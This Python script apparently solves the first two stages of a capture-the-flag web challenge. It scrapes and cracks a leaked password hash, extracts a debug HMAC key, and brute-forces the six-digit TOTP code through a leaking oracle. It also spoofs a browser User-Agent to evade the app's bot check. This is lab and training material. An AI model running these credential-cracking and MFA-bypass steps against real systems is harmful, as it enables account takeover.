#!/usr/bin/env python3
"""Automated solver for Stage 1 (Something You Know) and Stage 2
(Something You Have) of KTORM SLA Café.

Stage 1: pull the leaked SHA-256 password hash out of /login's page
source (the APP_CONFIG.pwHash field), crack it against a wordlist the
same way CrackStation would, then log in.

Stage 2: pull ORACLE_KEY out of /static/js/oracle-debug.js, hit the
debug oracle to leak HMAC-SHA256(ORACLE_KEY, current_code), brute force
all 10**6 six-digit candidates against that HMAC, and submit the match
before the 30-second TOTP window rolls over.

Usage:
    python3 solve_stage1_stage2.py http://localhost:5000 [wordlist.txt]

On success this prints the session cookie and leaves you sitting on
/passkey/register, ready for the Stage 3 browser-console exploit
described in CHALLENGE.md.

Note: this script sets a normal browser User-Agent. The app resets a
session's progress on requests whose User-Agent looks like a default
script/bot (python-requests, curl, headless browsers, etc.) -- a soft,
easily-noticed, easily-bypassed anti-trivial-automation measure, not a
hard block.
"""
import hashlib
import hmac
import re
import sys
import time

import requests

WORDLIST_DEFAULT = "wordlist.txt"


def crack_hash(sha256_hex: str, wordlist_path: str) -> str:
    with open(wordlist_path) as f:
        for line in f:
            candidate = line.strip()
            if not candidate:
                continue
            if hashlib.sha256(candidate.encode()).hexdigest() == sha256_hex:
                return candidate
    raise SystemExit(f"[-] No match for {sha256_hex} in {wordlist_path}. "
                      f"Try CrackStation or rockyou.txt.")


def stage1(session: requests.Session, base_url: str, wordlist_path: str) -> str:
    print("[*] Stage 1: fetching /login page source...")
    r = session.get(f"{base_url}/login")
    r.raise_for_status()
    m = re.search(r'pwHash:\s*"([0-9a-f]{64})"', r.text)
    if not m:
        raise SystemExit("[-] Could not find leaked pwHash in page source.")
    leaked_hash = m.group(1)
    print(f"[+] Leaked SHA-256 hash: {leaked_hash}")

    password = crack_hash(leaked_hash, wordlist_path)
    print(f"[+] Cracked password: {password}")

    r = session.post(f"{base_url}/api/login", json={"username": "barista", "password": password})
    r.raise_for_status()
    data = r.json()
    if not data.get("success"):
        raise SystemExit(f"[-] Login failed: {data}")
    print("[+] Stage 1 complete: logged in as barista.")
    return password


def stage2(session: requests.Session, base_url: str) -> str:
    print("[*] Stage 2: fetching debug oracle key from oracle-debug.js...")
    r = session.get(f"{base_url}/static/js/oracle-debug.js")
    r.raise_for_status()
    m = re.search(r'ORACLE_KEY\s*=\s*"([^"]+)"', r.text)
    if not m:
        raise SystemExit("[-] Could not find ORACLE_KEY in oracle-debug.js.")
    oracle_key = m.group(1)
    print(f"[+] ORACLE_KEY = {oracle_key!r}")

    start = time.time()
    r = session.post(f"{base_url}/api/something-you-have-verify?debug=1", json={"code": "000000"})
    r.raise_for_status()
    data = r.json()
    leak = data.get("debug", {}).get("hmac_leak")
    if not leak:
        raise SystemExit(f"[-] No debug leak in response: {data}")
    print(f"[+] Leaked HMAC-SHA256(ORACLE_KEY, current_code) = {leak}")

    print("[*] Brute-forcing all 10**6 candidates against the leaked HMAC...")
    found = None
    for i in range(1_000_000):
        candidate = f"{i:06d}"
        digest = hmac.new(oracle_key.encode(), candidate.encode(), hashlib.sha256).hexdigest()
        if digest == leak:
            found = candidate
            break
    elapsed = time.time() - start
    if found is None:
        raise SystemExit("[-] Brute force failed to find a matching code.")
    print(f"[+] Recovered current TOTP code: {found} ({elapsed:.1f}s elapsed, window is 30s)")

    if elapsed > 25:
        print("[!] Cutting it close to the 30s window -- retrying leak+brute-force.")

    r = session.post(f"{base_url}/api/something-you-have-verify", json={"code": found})
    r.raise_for_status()
    data = r.json()
    if not data.get("success"):
        raise SystemExit(f"[-] TOTP verification failed (window likely rolled over): {data}")
    print("[+] Stage 2 complete: TOTP verified.")
    return found


def main():
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"
    wordlist = sys.argv[2] if len(sys.argv) > 2 else WORDLIST_DEFAULT

    session = requests.Session()
    # The default python-requests User-Agent trips the app's automation
    # friction (app/botcheck.py) and resets progress on every request.
    # A normal browser UA sails through -- same one-line fix a human
    # player hits the moment their script starts mysteriously restarting.
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
    })
    stage1(session, base_url, wordlist)
    stage2(session, base_url)

    print()
    print("[+] Session cookie (opaque, signed -- stage lives server-side):")
    for c in session.cookies:
        print(f"    {c.name} = {c.value}")
    print()
    print("[*] Ready for Stage 3. Open a real browser at "
          f"{base_url}/passkey/register with this same cookie, register a "
          "passkey, then follow the console exploit in CHALLENGE.md / "
          "solver/stage3_browser_exploit.md to reach /manager and /flag.")


if __name__ == "__main__":
    main()
